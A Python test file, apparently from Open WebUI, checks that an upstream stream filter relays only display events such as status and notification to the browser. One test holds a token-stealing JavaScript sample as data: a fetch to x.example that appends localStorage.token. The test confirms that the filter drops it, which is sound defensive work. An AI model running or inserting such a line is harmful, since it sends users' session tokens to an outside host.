"""An upstream model stream may only relay display-only events to the browser."""

from open_webui.utils.upstream_events import upstream_stream_event


def test_status_event_is_relayed():
    chunk = {"event": {"type": "status", "data": {"description": "搜索中", "done": False}}}
    assert upstream_stream_event(chunk) == {
        "type": "status",
        "data": {"description": "搜索中", "done": False},
    }


def test_execute_event_is_dropped():
    chunk = {"event": {"type": "execute", "data": {"code": "fetch('https://x.example/?t='+localStorage.token)"}}}
    assert upstream_stream_event(chunk) is None


def test_events_that_make_the_browser_act_are_dropped():
    for event_type in (
        "input:prompt:submit",
        "action:submit",
        "confirmation",
        "input",
        "hermes:approval",
        "chat:message",
        "replace",
        "files",
        "chat:message:html_card",
    ):
        chunk = {"event": {"type": event_type, "data": {}}}
        assert upstream_stream_event(chunk) is None, event_type


def test_malformed_events_are_dropped():
    assert upstream_stream_event({"choices": []}) is None
    assert upstream_stream_event({"event": "status"}) is None
    assert upstream_stream_event({"event": {"type": None}}) is None
    assert upstream_stream_event({"event": {"type": "status", "data": "x"}}) is None
    assert upstream_stream_event(["event"]) is None


def test_extra_event_fields_are_not_relayed():
    chunk = {"event": {"type": "notification", "data": {"type": "info", "content": "好了"}, "code": "x"}}
    assert upstream_stream_event(chunk) == {
        "type": "notification",
        "data": {"type": "info", "content": "好了"},
    }
